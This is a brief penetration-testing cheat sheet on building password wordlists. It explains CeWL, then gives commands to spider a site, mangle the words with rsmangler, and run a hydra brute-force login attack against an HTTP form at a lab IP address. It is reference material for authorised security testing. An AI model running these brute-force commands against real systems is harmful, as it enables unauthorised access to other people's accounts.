### Cewl
CeWL is a ruby app which spiders a given url to a specified depth, optionally following external links, and returns a list of words which can then be used for password crackers such as John the Ripper.
* `cewl -d 2 -m 5 -w docswords.txt https://example.com`
* In this case I'm scanning to a depth (-d) of 2 and collecting words with a minimum length (-m) of 5 and saving to a file (-w)
* `rsmangler --file wordlist.txt -x 12 -m 9 -l -s -e -i -p -u -a > mangled.txt`
* `hydra -V -L Desktop/usernames.txt -P Desktop/mangledDuane.txt 10.0.5.20 http-post -f -t 4`